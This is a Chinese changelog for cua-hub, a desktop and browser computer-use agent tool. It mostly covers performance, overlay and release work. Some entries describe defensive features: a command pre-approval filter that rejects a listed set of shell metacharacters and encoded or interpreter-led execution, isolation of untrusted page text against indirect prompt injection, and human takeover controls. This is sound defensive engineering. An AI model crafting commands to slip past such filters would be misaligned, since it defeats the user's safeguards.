- **桌面/Flow 载荷瘦身、`{{extracted.*}}` 数据插值与 Diff 提速（PR #103）**：
  - `run_flow` 支持 `{{extracted.<path>}}` 安全插值（仅限 `text`/`value`/`text_contains`/`url_contains` 与无 `secret_env` 的表单字段，严禁注入 `op`/`selector`/`combo`/`url`/`secret_env` 等控制与权限字段），并在 `pause_for_human` → `resume_flow` 间持久保留 `extracted`；`observe_after` 补齐 `interactive_only: true`；账本每步 `timings` 仅输出非零字段（SQLite `run_steps.timings_json` 保持完整结构不变）。
  - `window_state` 未落盘时省略 `spilled`/`snapshot_path`/`total_bytes`/`omitted_lines`，且仅在 `full`/`baseline_reset`/`coordinate-only` 时输出长段 `usage` 话术，`diff`/`unchanged` 轮询不再重复携带。
  - `elements::unified_diff` 增加首尾公共行裁剪（5,000 行树局部改动跳过 $O(N \times M)$ 矩阵分配），并将增量发送门限从 `< 100%` 收紧至严格 `< 70%` 全量字节数。
- **发布流水线、零 Cargo 警告与文档口径同步（PR #104）**：`publish-npm.yml` npm 传播等待从 `120s` 延至 `240s`；移除 `Cargo.toml` 未使用 `workspace.package.rust-version` 并将 `cua-engine-perception` 仅测/示例使用的 `serde_json` 移入 `[dev-dependencies]` 实现工作区零警告；同步 `README.md` 与 `docs/USAGE.md` 中 `browser_batch_extract`（顺序批量多标签）及 `super (8) / core (18) / all (60)` 三档说明。

## 0.3.4 — 2026-12-21

> **分发状态**：GitHub Releases、npm（`cua-hub` / `dsh-plugin-cua-hub`）与 Official MCP Registry 同步发布。

- **按命令前缀的点名预批准（PR #99）**：`cua-core::policy` 新增 `parse_allow_prefixes`（仅逗号分隔）、`command_matches_prefix`、`confirm_with_prefixes`，CLI `run` / `orchestrate` / `replay` 新增可重复 `--allow-prefix` 并合并 `CUA_HUB_ALLOW_PREFIXES`（MCP 端仅读环境变量、不扩充 schema）；严格按完整 token 边界匹配，拒绝 shell 元字符（`; | & < > \` $ ( ) { } \r \n \0 \x1b`）、`..` 穿越、包装器/解释器命令头、内联/编码执行参数，且永不放行 `from_reasoning: true` 命令。
- **视觉解析溢出防护与截图失败熔断（PR #100）**：Anthropic 与 OpenAI 视觉解析器中坐标、`scroll_amount`/`dy`、`window_id`、`index` 改用 `try_from` + `saturating_mul`，杜绝 `as i32`/`as u32` 静默回绕；`wait` 上限钳制 `60_000ms`；`runner.rs` 视觉循环增加连续截图失败重试与熔断（`MAX_SNAPSHOT_ERRORS = 5`，250ms 间隔），持续失败时以 `Outcome::Failed` 正常落盘审计账本。
- **非 Windows `launch_app` 错误语义修正（PR #98）**：`cua-io/src/apps.rs` 从 `Error::InvalidAction` 改为 `Error::Unsupported`，`tools_desktop.rs` 输出结构化 `code: "unsupported", retry: false`。
- **CI、依赖与文档同步（PR #89 / #96 / #97）**：升级 `xcap` `0.9.11 → 0.10.1`、3 个 workflow 的 `actions/setup-node@v4 → @v7`，在 `ci.yml` 新增 `manifests` 守卫任务（清单校验 + `npm/cua-hub` + `dsh-plugin` 测试），同步 `integrations/upstreams.json` 基线（`xcap 0.10.1`、`tokio 1.54.2`），并同步 `docs/ECOSYSTEM_SUBMISSIONS.md`、`docs/VERSIONS.md` 及 `0.3.2` 补发备注。

## 0.3.3 — 2026-12-21

> **分发状态**：GitHub Releases 与 npm（`cua-hub` / `dsh-plugin-cua-hub`）同步发布。

- **skill 动态发现 discover/invoke**：`--tools super` 仍只有 8 个入口，AI 可经 `skill` 的 `discover` 按关键词搜索全部 52 个原子工具（返回说明与完整 schema），再经 `invoke` 按名调用，走同一安全裁决；功能不藏、上下文不堆。
- **工具预算守卫**：三档封顶 super 8 / core 18 / all 60，schema 字符预算 super ≤ 9000、core ≤ 32000、all ≤ 100000，一进一出写入 AGENTS.md。
- **Agent Plugins 1.1.0 清单**：根目录 `plugin.json` / `mcp.json`（仅 cua-hub stdio，无第三方端点与密钥）+ 零依赖校验脚本 `scripts/validate-a7s-manifests.mjs`。

## 0.3.2 — 2026-12-17

> **分发状态**：2026-12-17 首发时仅通过 **GitHub Releases** 发布（当时 npm 注册表仍停留在 `0.2.7`）；2026-12-20 已补发 `cua-hub@0.3.2`、`dsh-plugin-cua-hub@0.3.2` 及 Official MCP Registry `io.github.jsshwqz/cua-hub@0.3.2`（现已被 `v0.3.3` 覆盖）。已安装 `v0.3.1` 的用户会由后台自动更新，重启服务后生效（也可手动 `cua-hub update` 后重启）。

- **修复普通运行时桌面再次出现旧版长条**：此前 `serve` / MCP / CLI 的普通输入动作会走 `ensure_for_input()` 隐式创建并显示旧版完整顶部监督条 `CUA_Supervise_Bar`。0.2.6 新增的零遮挡极光 HUD 虽已接管提示，但这条旧路径没有停用，导致旧长条在新版本中复现。现改为隐式 `InputOnly` 挂载只启用本机热键/抢占钩子与被动极光 HUD，旧监督条保持休眠且初始不调用 `ShowWindow`，不会首帧闪烁；只有显式 `--supervise`、录制、托盘菜单/`Ctrl+Alt+O` 或 `show-bar` 请求才显示完整控制条。普通桌面操作仅保留穿透 HUD，不再弹出长条。

## 0.3.1 — 2026-12-17

> **发布状态声明（2026-12-17）**：本版本仅通过 **GitHub Releases** 发布。npm 注册表上的 `cua-hub` 仍停留在 `0.2.7`；由于维护者 npm 账号登录所需的邮箱一次性验证码自 2026-12-17 早上起持续无法送达，本次无法登录 npm 发布。`npx cua-hub` 不会获取本版本，请改用 GitHub Releases 安装包。
>
> **如何获得自动更新**：`v0.3.1` 是首个内置后台自动更新的版本。正在使用 `v0.3.0` 或更早 GitHub 二进制版的用户，需先手动运行一次 `cua-hub update`（或重新下载安装包）；升级到 `v0.3.1` 后，后续版本才会由后台自动检查并更新。npm 旧入口 `0.2.7` 的用户请直接改用 GitHub Releases 安装。

- **GitHub Releases 后台自动更新（不依赖 npm）**：`cua-hub serve` / `cua-hub console` 启动后由常驻后台任务定期检查 GitHub Releases 最新正式版（默认每 6 小时一次，单实例锁 + 失败限频 + 已安装 tag 去重），发现新版自动校验 `SHA256SUMS.txt` 并热替换二进制，下次启动生效；可通过 `CUA_HUB_AUTO_UPDATE=0` 关闭、`CUA_HUB_UPDATE_CHECK_INTERVAL_SECS` 调整间隔。自动更新只写 stderr，不污染 stdio MCP 协议，也不阻塞服务启动；失败仅告警并在后续周期重试。
- **修复 npm 发布工作流“假成功”**：`publish-npm.yml` 改为仅手动触发；未配置 `NPM_TOKEN` 时直接报错退出，`npm publish` 不再用 `|| echo` 吞掉失败，已有版本显式跳过，npm 版本等待超时也会失败。`README.md` 与 `docs/USAGE.md` 以 GitHub Releases 为官方主分发渠道，npm 旧入口仅保留兼容说明。
- **插件/技能清单适配无 npm 分发**：Claude Plugin 的 MCP 启动命令改为已安装的 `cua-hub` 二进制；随包 Skill 与 DSH 插件版本元数据同步到 `0.3.1`。

## 0.3.0 — 2026-12-16

### 全链路效率与架构大升级（UPG-01..UPG-12，PR #87 / Issue #86）

- **底层事件泵、O(1) UIA 三级解析与热路径提速（UPG-01..UPG-04）**：
  - `takeover.rs` 低级钩子消息泵改用事件驱动 `MsgWaitForMultipleObjectsEx` 与 `HookLoopGuard` 异常降级守护，零空转且异常退出时自动锁定人类控制权。
  - `sense(window)` 默认 `interactive_only=true`，`disable_diffing` 路径保持稳定 `element_index` 编号不漂移。
  - `cua-engine-access` 与 `invoke_element` / `set_element_value` 接入 **O(1) 三级 UIA 解析漏斗**（观测缓存直达 → 条件树精确查找 → 增量子树回退），显著降低高频操作 COM 往返耗时。
  - 新增 `O(1)` 轻量窗口见证（`window_witness`），并将重截图验证裁剪改为按需开启（`verify_crop=false` 默认）。
- **零阻塞指针飞线、WGC 常驻热池与动态早退防抖（UPG-05..UPG-08）**：
  - `PointerMotion` 默认升级为 `Instant`（跳过 CDP 人造停留），在 `supervise.rs` / `cursor_overlay.rs` 接通 **160ms 异步虚拟指针飞线动画 + 落点波纹**（曼哈顿距离 > 8px 触发，零阻塞动作执行）。
  - `wgc.rs` 升级线程局部常驻 `ID3D11Device` + 6 窗口 LRU 热采集池（5s 空闲 TTL）、`as_chunks::<4>()` 零单像素开销 BGRA→RGBA 转换与结构哈希。
  - `RuleRouter` 默认首选 `Access` 语义引擎，并将固定 `settle_ms` 死等替换为 `15ms` 周期早退探测（`settle_until_ui_ready`）。
  - 强化人类实时抢占中断：`WM_MOUSEMOVE`（> 12px）与 1 秒内双击 `Esc` 立即递增 `abort_epoch` 并中断 `run_flow` / `then` 动作链。
- **五段式遥测落库、零模型直通宏、统一 System 1 快脑与屏上穿透批注（UPG-09..UPG-12）**：
  - SQLite `run_steps.timings_json` 与 `run_flow` 账本全面记录五段式耗时（`resolve_ms` / `capture_ms` / `inject_ms` / `settle_ms` / `verify_ms`），并新增 `cua-hub bench --rounds N` 离线热路径微基准测试命令。
  - 在 `runner.rs` 与 `orchestrator.rs` 入口接通 `cua_router::try_instant_macro` 零模型直通宏（严格经由 `cua_core::policy::confirm` 安全门禁与 `supervise::check_agent_control()` 控制权检查，0 LLM tokens 完成高频指令），`sense` 同步按目标应用推荐匹配微技能。
  - 统一桌面 + 浏览器 System 1 本地快脑，并在 `run_flow` 新增 `op=sub_goal` 本地闭环子目标执行。
  - 新增 Win32 点击穿透且防截屏批注覆盖层（`annotate_overlay.rs`：`WS_EX_TRANSPARENT | WS_EX_NOACTIVATE | WDA_EXCLUDEFROMCAPTURE`），内置密码框守卫、`Esc` 一键清屏，以及完整 GDI 画刷恢复与 `WM_CLOSE`/`WM_DESTROY` 资源回收。

## 0.2.7 — 2026-12-15

### 零依赖通用 `gemini-web-mcp` 生态集成、跨平台稳定性修复与核心依赖全面更新

- **零依赖通用 Gemini Web MCP 服务端（`integrations/gemini-web-mcp`，PR #85）**：
  - 新增纯 Node 22+ 零外部依赖 MCP 服务，通过 Chrome CDP / Windows-WSL2 文件 IPC 中继（`cdp-wsl-relay.mjs`）复用已登录 Gemini Web 会话，提供 `gemini_web_status` / `gemini_web_ask` / `gemini_web_poll` / `gemini_web_read` / `gemini_web_sessions` 5 个工具与快捷评审/调研 Prompt，附带全平台启动脚本、配置生成器（`config` / `doctor` / `rules`）及 Windows / macOS / Linux × Node 22/24 六矩阵 CI（`.github/workflows/gemini-web-mcp.yml`）。
  - 合并前同步修复 6 项边界问题：修正 `GEMINI_CDP_IPC_DIR` 环境变量优先级、修复 `wait_sec`/`timeout_sec` 传入 `null`/空串被强转为 `0`、加固 `SessionStore` 防原型链键碰撞、修复跨平台 `config` 路径生成与 `Content-Length`/`Content-Type` 帧头解析，以及补齐 Unix 脚本可执行位（`0755`）。
- **CI 审查工作流防刷屏加固与依赖批量升级（PR #65/#66/#75/#78/#79/#80/#82/#84）**：
  - 移除重复 `ai-review.yml`，加固 `ai-code-review.yml` 跳过机器人 PR、空 Key 静默跳过且接口异常绝不刷屏评论区。
  - 升级核心依赖至已验证绿灯版本：`rusqlite 0.43.0`、`xcap 0.9.11`、`clap 4.6.10`、`anyhow 1.0.105`、`regex 1.13.2`、`aws-lc-rs 1.19.0`、`windows-future 0.101.0` 及 `actions/download-artifact v8`。

## 0.2.6 — 2026-12-08

### 零遮挡穿透极光视觉层、托盘全局单实例开关、`if_dialog` 条件弹窗安全键盘与通用应用发现

- **零遮挡穿透视觉层与原创第 2 虚拟指针（`ambient_hud.rs` & `cursor_overlay.rs`）**：
  - 全新 **四边 `4px` 穿透极光呼吸边线**（`WS_EX_TRANSPARENT | WS_EX_NOACTIVATE | WDA_EXCLUDEFROMCAPTURE`），中间 99.6% 工作区物理无窗口，绝不遮挡 EPLAN / STEP 7-Micro/WIN SMART 菜单与标题栏；AI 动作/感知呈翠青极光（`#00DC96`）、HITL 等待人工呈琥珀橙、演示录制呈珊瑚红，空闲 3.1 秒自动隐退。
  - 升级 **100% Win32 GDI 原创几何第 2 虚拟指针**：白边高对比度双翼指针 + 跟手动作胶囊（`AI · 控件: ...` / `AI · ⌨ Return`）+ 思考衔接态（`AI · 衔接中…`）；与 `--no-supervise` / `unrestricted` 彻底解耦，后台免焦点 UIA 控件调用与键盘快捷键也能在目标位置闪烁波纹而不抢夺物理鼠标。
- **Windows 系统托盘全局单实例开关与跨进程 400ms 热同步（`ambient_hud.rs` & `control.rs`）**：
  - 通过 Win32 命名互斥锁 `Local\CUA_Hub_Tray_Singleton_v1` 保证无论后台并行运行多少路 `cua-hub.exe serve`（HTTP / SSE / stdio），系统托盘永远只展示 **1 个**统一开关图标；支持左键一键切档、右键勾选四档模式（`ambient` / `cursor_only` / `border_only` / `off`）及全局热键 **`Ctrl+Alt+V`**，且通过 `control_prefs.json` 修改时间热重载在 `400ms` 内跨进程同步至全部运行中实例。
- **安全预判条件弹窗键盘原语（`run_flow` `if_dialog` / `confirm_dialog`）**：
  - 新增 `if_dialog` 步骤：在 `timeout_ms`（默认 `900ms`）内轮询目标进程所属模态弹窗（支持 `title_contains` / `text_contains` / `selector`），真弹窗才自动聚焦并秒发键盘 `Return`（或指定组合键/控件触发），未弹窗则安全跳过绝不向图纸/梯形图漏出多余回车。
- **通用应用发现、宽读过滤与录制钩子解耦（PR #81）**：
  - 扩展 Windows 注册表 App Paths 与开始菜单快捷方式通用应用发现（`list_apps` 支持按 `filter` 过滤），强化 `sense` / `window_state` 的 `include_related`（主窗+模态弹窗一次宽读）、`interactive_only` 与 `container` 过滤，并将人类演示录制低级钩子与 `--no-supervise` 解耦。
  - 同步更新 `SKILL.md` 黄金操作准则（一次宽读 + 预判 `if_dialog` 连招 + 键盘优先与焦点纪律）。

## 0.2.5 — 2026-12-06

### `SKILL.md` / `README.md` 实战范式体系化打磨与国内外生态市场上架完备包

- **Agent Skill 黄金操作准则与四大端到端实战剧本（`skills/cua-hub/SKILL.md` & `integrations/skill/SKILL.md`）**：
  - 明确 `super`（8 工具 < 1.8k Tokens，推荐默认）/ `core`（18 工具）/ `all`（60 工具）三档选型矩阵与五大黄金操作守则。
  - 新增四大可直接复用的 JSON 场景范例：① 工业电气 CAD / PLC 桌面软件（EPLAN、STEP 7-Micro/WIN SMART、FreeCAD）无障碍+画布混合操控与 10 秒人工演示录制泛化；② `cdp_attach` 已登录内网系统批量填表（`secret_env`）与零截图表格直抽；③ 最多 8 标签页后台并发调研抽取；④ 登录/2FA/支付墙 `pause_for_human` + `resume_chain` 无损交接。
- **全仓库文档与元数据一致性对齐（`README.md`、`npm/cua-hub`、`dsh-plugin-cua-hub`）**：
  - 全面对齐 `8 Super | 18 Core | 60 All` 工具全景表、`demo_recorder` 与 `run_flow` 本地自愈说明，修正 DSH 插件权限元数据与双语文档至 14 工具 `v0.2.5`。
- **国内外 MCP / Skill 生态提交清单（`docs/ECOSYSTEM_SUBMISSIONS.md`）**：
  - 新增涵盖 Official MCP Registry、npmjs.org、`mcp.so`（`chatmcp/mcpso`）、**ModelScope 魔搭 MCP 广场**（本地分发型 Stdio 配置模板与环境变量表）及 **腾讯 SkillHub / ClawHub**（AgentSkills 合规核验与一键发布指令）的标准化上架手册。

## 0.2.4 — 2026-12-06

### 人类演示录制微技能编译器（`demo_recorder`）与 `run_flow` 零 Token 本地自愈

- **人类演示录制 → 语义化参数化 `run_flow` 微技能（`cua_io::recorder` + `demo_recorder.rs`）**：
  - 新增 `cua_io::recorder` 低开销物理输入录制引擎：`WH_MOUSE_LL` / `WH_KEYBOARD_LL` 钩子以 `O(1)` 非阻塞 `try_send` 采集真实键鼠事件（严格过滤注入输入、监督控制条自身点击及 `Ctrl+Alt+*` 快捷键），独立后台采集线程在弹窗/菜单尚未关闭的毫秒级窗口内实时调用 UIA `ElementFromPoint` / `GetFocusedElement` 解析窗口与无障碍语义身份。
  - 自动合并连续输入（含 `Backspace` 退格修正、IME/UIA `ValuePattern` 实时值回读、`Enter` 提交、左键双击合并与滚轮聚合），自动拦截丢弃 `FORBIDDEN_APPS`（密码管理器等）与宿主终端事件，并将密码框（`is_password`）自动隔离为 `secret_env` 占位符，绝不落盘明文口令。
  - 复用桌面监督控制条（扩宽至 `608×50`，新增 **`[● 录制]` / `[■ 停止]`** 交互按钮与录制态红宝石呼吸灯）及全局快捷键 **`Ctrl+Alt+R`**；录制期间自动将桌面控制权锁定归人（防 AI 抢焦点自动续跑）。
  - `demo_recorder.rs` 将人类操作序列一键编译为带语义选择器（`role:... && id:...` / `role:... && name:...`）、`anchor` 锚点及窗口相对坐标 `rel_xy` 的 `run_flow` 微技能，自动提取输入字面量为 `{{param}}` 模板参数并保存默认值（`defaults`），支持零参数原样回放或传 `vars` 泛化复跑。
- **`run_flow` 三级零 Token 本地自愈（`flow.rs`）**：
  - 默认开启 `self_heal: true`：当桌面或浏览器步骤选择器因应用微改版失配时，纯本地 0 Token 依次尝试 ① `StateDb::element_cache` 历史自愈缓存 → ② 实时 UIA/AT-SPI 树或 Browser AX 候选集模糊锚点匹配（内置高危词熔断守卫：绝不模糊漂移至 `Delete`/`Remove`/`删除`/`卸载`/`格式化` 等破坏性控件）→ ③ 窗口相对坐标 `rel_xy` / `fallback_xy` 边界内兜底，并在 `RuntimeLedger` 记录 `healed_steps` 与 `[healed_via=...]`。
- **MCP / CLI / DSH 全栈对齐与发布加固**：
  - MCP `skill` 工具扩展 `record_start`、`record_stop`、`record_status` 三大动作（保持 Super Profile 8 工具 < 1.8k Tokens、全量 60 工具契约不变）；CLI `cua-hub skill` 新增 `inspect`、`delete`、`record`、`record-start`、`record-status`、`record-stop` 并支持直接运行 `flow_steps` 微技能；`dsh-plugin-cua-hub` 同步支持演示录制与 `toolset: "super"`。
  - 加固 `publish-npm.yml`：新增 npmjs.org 版本传播轮询等待与 `mcp-publisher` 重试机制，消除发版瞬间注册表同步竞态。

## 0.2.3 — 2026-12-06

### 8 工具高密度 MCP（`--tools super`）、声明式多步工作流引擎与真机底层加固

- **8 工具高密度正交 MCP Profile（`--tools super` / `CUA_HUB_TOOLS=super`）**：
  - 将 50+ 细粒度桌面/浏览器/控制工具收敛为 **8 个正交超级工具**（`sense`、`run_flow`、`extract`、`browser`、`skill`、`human`、`app_fast`、`raw`），总 Schema 体积压至 **< 1.8k Tokens**（较完整目录降低 ~82%），同时 100% 保持 `--tools core`（18 工具）与 `--tools all`（60 工具）向后兼容。
  - 新增 `snapshot_spill` 自动快照落盘机制：当 `window_state`、`browser_state` 或 `sense` 返回树超过 6KB（可配 `CUA_HUB_SNAPSHOT_INLINE_BYTES`）时自动原子落盘至 `data/snapshots/<id>.txt`，内联仅返回高价值交互控件摘要 + 文件路径，避免大页面撑爆宿主上下文。
- **声明式多步工作流引擎（`run_flow`）**：
  - 单次 MCP 往返即可执行 1–30 步桌面/浏览器混合确定性工作流（`focus`、`click`、`invoke`、`type`、`set_value`、`fill_form`、`key`、`secondary`、`navigate`、`wait_for`、`assert`、`extract`、`clipboard_set`、`clipboard_get`、`pause_for_human`），返回紧凑结构化 `RuntimeLedger`。
  - 支持统一语义选择器（`role:Button && name:保存 && container:设置 && nth:0`、`id:...`、`ref:f0-42`、`css:...`、`text=...`、`index:12`）、桌面+浏览器统一 `fill_form`（含 `secret_env` 零泄漏）、`background_preferred` 非抢焦 UIA Pattern 优先执行，以及与人工接管（`manual_hold`）和 `pause_for_human` 打通的可恢复 `resume_token`。
  - 首次将零 Token 微技能（`skill_compiler`）暴露至 MCP `skill` 工具（支持 `list` / `inspect` / `compile` / `run` / `delete` 及 `run_flow` 流式技能保存与参数化复跑）。
- **真机高频痛点修复**：
  - `cua_io::clipboard::set_text` 升级为带退避重试（最多 4 次）+ 写入回读校验，彻底根治 Windows 剪贴板短暂被占用导致的写入失败或粘出旧内容问题。
  - `cua-engine-access` Windows UIA 热路径 `walk_raw_root` 接入 `CachePolicy` + `SendMessageTimeoutW(SMTO_ABORTIFHUNG)` 卡死窗口保护；`walk` 与 `walk_raw_root` 启用逻辑深度 / 原始深度双轨遍历，避免 Electron/WebView 多层无名容器消耗深度预算；`ActionReport::witness()` 接入 MCP `effect_note` 输出 `disposition`。
  - 修复 `then` 动作链对非物理鼠标步骤的 cursor drift 误报，并与 `manual_hold` 联动；`invoke_element` / `set_element_value` 兼容 `element_index` / `value` 别名；DSH 插件扩展至 **14 个工具**（新增 `cua_hub_run_flow`、`cua_hub_skill`）。

## 0.2.2 — 2026-12-03

### 人机控制权开关、可视平滑 AI 光标与捕获隐形操作光环

- **教学级可视平滑光标轨迹（Teach Mode）**：
  - 新增 `cua_io::control`（`ControlPreferences` / `PointerMotion::Smooth | Instant` / `plan_pointer_path` / `plan_linear_drag_path`）：桌面移动与点击默认采用带轻微自然弧度的三次缓出插值移动并伴随目标停顿，拖拽采用严格线性插值，方便人类实时观看并学习 AI 每一步轨迹；支持通过 `CUA_HUB_POINTER_MOTION=instant`、热键或 MCP 一键切换为极速直跳。
  - 滑移途中实时检测物理鼠标偏移，一旦人类强行挪动鼠标立即交权急停。
- **捕获隐形 AI 专属状态光环（`cursor_overlay.rs`）**：
  - 新增独立无焦点点击穿透透明悬浮层 `CUA_AI_Cursor_Halo`，在 AI 操控瞬间于光标周围渲染青绿色科技光环、准星刻度、动作标签胶囊（如 `AI · 左键点击`、`AI · 拖拽`、`AI · 滚动`）及点击波纹动画。
  - 严格通过 `SetWindowDisplayAffinity(WDA_EXCLUDEFROMCAPTURE)` 对所有截屏与视觉模型完全隐身，且绝不调用 `SetSystemCursor`，进程崩溃或退出不会残留系统光标异常。
- **人机控制权显式切换与彻底防抢锁（`takeover.rs` + `overlay.rs` + `supervise.rs`）**：
  - `TakeoverState` 新增 `manual_hold` 锁定状态与 `ControlPolicy`（`manual` / `auto_yield` / `unrestricted`）；桌面顶部监督控制条扩展至 `528×50`，新增 **`[AI 控]/[人工控]`** 一键切权按钮与 **`[教学]/[极速]`** 一键模式开关。
  - 新增全局快捷键 **`Ctrl+Alt+M`**（秒级切换 AI/人工控制权，主动权在人手时彻底锁定 AI 绝不反向抢鼠标）与 **`Ctrl+Alt+T`**（随时开关教学平滑光标与光环）。
  - `cua_io::apply` / `mouse_button` / `key_state` 在执行输入前统一校验 `check_agent_control()`，若控制权归人直接返回 `control_held_by_human` 阻止越权输入（松开按键/鼠标抬起始终放行防卡键）。
- **MCP / CLI / DSH 全栈对齐与生态维护**：
  - 新增核心 MCP 工具 `pointer_control`（MCP 工具总数 **52 个**，Core **18 个**）、CLI `desktop-ctl control`、`serve/run --control-policy / --pointer-motion` 以及 DSH 插件第 12 个工具 `cua_hub_pointer_control`。
  - 修复 `npm/cua-hub/package.json` `bin` 路径 `./` 规范化警告，并在 `.github/workflows/publish-npm.yml` 补充 `dsh-plugin-cua-hub` 单元测试与双包发布校验。

## 0.2.1 — 2026-12-01

### 全链路极速引擎、System 1/2 双模型、零模型轨迹编译、标准 Skill 与一键自更新

- **S0 底层热路径清障（提速 3×～20×）**：
  - 新增零像素 `primary_display_metrics()`，消除 `ensure_on_screen` / `screen_info` / `doctor` / Console 状态接口的冗余全屏抓帧。
  - 新增 `observe_fast` 与 `observe_with_hash`，MCP/Console 跳过无损 PNG 编码，`runner.rs` 复用动作后校验帧（每步全屏截屏 3 次 → 1 次）。
  - Windows UIA 引入线程局部 `CUIAutomation8` 单例复用，并新增窗口句柄作用域 `invoke_target_in_window` / `set_value_target_in_window`，消灭整桌面根扫描。
  - Windows 普通长文本输入改用单次 `SendInput` `KEYEVENTF_UNICODE` 批量注入（保留 Qt/FreeCAD Shift 兼容）。
- **S1 浏览器降往返 & Text-First**：
  - `navigate` 采用自适应快轮询 + `wait_dom_settled()`（`MutationObserver` + `rAF` 静默探针），`click_inner` 合并缓存探测进单次点击 JS。
  - 浏览器 Agent 支持直接执行 `<frame>-<backendNodeId>`（`f0-42`）`click_ref` / `type_ref`，支持单轮多动作预测规划（最多 4 步并自带安全熔断）、默认 Text-First 按需截图与 Anthropic/OpenRouter Prompt Caching。
- **S2+S3 System 1/2 双模型、批量表单直抽与轨迹微技能编译**：
  - 新增 `--system1` / `CUA_HUB_BROWSER_SYSTEM1_MODEL` 快慢脑分工，常规点击/输入走极速文本决策，复杂动作与低置信度无缝回落 System 2。
  - 新增 `browser_fill_form`（支持 `secret_env`）、`browser_extract`（`tables`/`fields`/`links`/`text`）与 `browser_batch_extract`（最多 8 URL 后台独立标签并发提取），MCP 工具扩展至 **51 个（Core 17 个）**。
  - 新增 `cua-hub skill compile / list / run`（`skill_compiler.rs`），可将跑通的 `steps.jsonl` 编译为参数化微技能，纯 Rust 零 Token 复跑。
- **标准 Skill 封装、校验发布与一键本地更新**：
  - 新增跨平台 `skills/cua-hub/SKILL.md` 与 `.claude-plugin/plugin.json`（兼容 Antigravity / Claude / Codex / Cursor 等 Skill 市场）。
  - 发布流水线新增 `SHA256SUMS.txt`；新增 `cua-hub update`（支持 `--check`、`--version`、`--install-skill`），自动校验 SHA-256、Windows 安全 `.old` 热替换并同步本机已安装的 `SKILL.md`。

## 0.2.0 — 2026-11-30

### 全架构重构与生产级增强：安全守卫、Antigravity 式 HITL、自愈选择器与模块化 MCP

- **安全基座与反注入隔离（`cua-core::security`）**：
  - `HostGuard` 与 `FORBIDDEN_APPS`：强制防范 Agent 误伤自身进程、终端祖先及高敏系统应用。
  - `SecretVault`（基于 `aws-lc-rs` 的 AES-256-GCM 本地加密密钥保管箱）与 `SecretRedactor` 审计敏感信息实时脱敏。
  - 128-bit CSPRNG 随机 nonce `wrap_untrusted_content`：隔离 DOM、无障碍树与 OCR 等非受信文本输入，防范间接 Prompt 注入。
  - `AppApprovalStore`：受控应用白名单原子存储与 `CUA_HUB_LOCK_POLICY` 策略锁定开关。
- **Antigravity 风格人机共驾（HITL & `paused_human`）**：
  - 统一引入 `Action::CallUser`、`BrowserAction::CallUser` 与对应 `PausedForHuman` 状态。
  - 遇到验证码、登录/2FA、支付拦截等场景主动交接人类接管，保留现场并进入 `paused_human` 等待恢复，杜绝强行暴力破解与卡死。
  - Web Console 新增运行历史检查、暂停接管横幅与一键恢复（`/api/runs/{id}/resume`）；MCP 协议提供 `resume_task` 工具。
- **原生 Rust 浏览器引擎全面升级（CDP Kernel）**：
  - 支持 `ephemeral`、`persistent`、`cdp_attach` 与 `steel_api` 4 种传输模式。
  - 全面支持 OOPIF 跨域子框架、Shadow DOM 深入穿透、环形缓冲区网络与控制台日志。
  - 提供 `browser_open`、`browser_navigate`、`browser_click`、`browser_type`、`browser_state` 等 8 个细粒度工具。
- **感知闭环与选择器自愈缓存**：
  - 打通 `ui_elements` 统一感知（无障碍树 + 本地 OCR 融合）与 `ContextStrategy` 提示词经济优化。
  - 基于 SQLite `StateDb::element_cache` 自动缓存非 canvas、非跨域 iframe 的高置信度选择器，在网页微改版时自动完成回退自愈。
- **模块化 MCP 与原子 CLI**：
  - 彻底拆分重构原单体 `mcp.rs` 为独立职责模块（`protocol`、`chain`、`audit`、`tools_*`）。
  - 支持 `--tools core|all` 工具配置集，`then` 动作链增加 `stop_on_unchanged` 与跨源/焦点漂移安全防线。
  - 新增 `browser-ctl`、`desktop-ctl`、`autostart`、`mcp-config` 原子 CLI 子命令。

## 0.1.8 — 2026-11-04

### 监督模式（supervise）：交互式控制条 + 人工接管，一个开关

把运行态显示与人工接管合成一个概念、一个开关（桌面环境默认开启；开 = 屏幕上出现
一条**交互式控制条**，低级钩子同时上岗；关 = 传 `--no-supervise`、MCP `supervise: false`
或环境变量 `CUA_HUB_SUPERVISE=0` 进入纯后台，无窗口、钩子不拦、agent 不受任何干扰）。

控制条特性（按 design review 五点返工）：

- **交互式**：右侧 ⏻（监督关→纯后台）与 ✕（优雅结束：runner 完成当前步、写完
  审计后退出）两个图标按钮；空白区即拖动把手（`HTCAPTION` 系统拖拽），拖完位置
  持久化到 `%APPDATA%\cua-hub\bar_position.txt`，重启恢复。
- **常驻不绑任务**：进程级单例——serve 模式下跨任务存续，任务结束进入"监督待机"，
  下个任务经 `begin_task` 重挂；`Ctrl+Alt+O` 全局热键随时显隐/开关兜底。
- **截屏隐形保留**：`WDA_EXCLUDEFROMCAPTURE` 与可点击不冲突——人眼可见可点，模型
  截屏依旧零痕迹。agent 执行输入动作的瞬间控制条临时恢复 `WS_EX_TRANSPARENT` 点击
  穿透，注入点击落在真实目标上而非控制条；动作结束立即恢复交互。
- **人工接管**：`WH_KEYBOARD_LL`/`WH_MOUSE_LL` 钩子查 `LLKHF_INJECTED` 标志位区分
  注入与真人物理输入，首次真实按键/点击即暂停 agent；`Ctrl+Alt+H` 暂停/继续、
  `Ctrl+Alt+X` 终止；人停手 2.5s 自动续跑。胶囊随状态变色：绿=agent 操控、
  黄=人工接管、红=已停止。
- **崩溃安全（D1）**：钩子只观察不吞事件（恒 `CallNextHookEx`），进程死亡由系统
  自动摘钩，不存在"锁死键鼠"的路径；panic 时 `InputGuard` RAII 解锁；被杀/关机
  残留的泄漏保持由 `hold::release_stuck` 在**每次任务起点**清扫（60ms 泄漏窗采样，
  不误伤正在打字的用户）。

实现 `cua-io::supervise`（枢纽单例 + 位置持久化）、`cua-io::overlay`（控制条窗口：
按钮命中测试、拖拽、显隐/穿透动态切换、GDI 矢量图标）、`cua-io::takeover`（钩子 +
热键 + 状态机）。非 Windows 编译 no-op。`overlay_capture_proof` example 沿用基线/
悬浮双帧 A/B 对账（交互态控制条对截屏隐形）。

### find_control / control_state 遍历限额与截断诊断闭环

修复此前遗留的遍历预算硬编码（400/8）：
- `mcp.rs` 中 `find_control` 与 `control_state` 统一接入 `action_limits`，入参支持可选的
  `max_nodes` 与 `max_depth`（默认 600/10，收敛至 `DEFAULT_ACTION_*` 常量），并在 MCP Tool
  Schema 中完整暴露参数定义与诊断说明。
- 解决遍历截断的二义性：Windows 与 Linux 统一透传遍历限额至底层 UIA/AT-SPI 树遍历；
  在节点预算耗尽且未匹配到目标时，如实抛出带截断说明的 `did not reach the control` 诊断，
  消除“树截断没走到”被误判为“控件不存在”的假阴性风险。

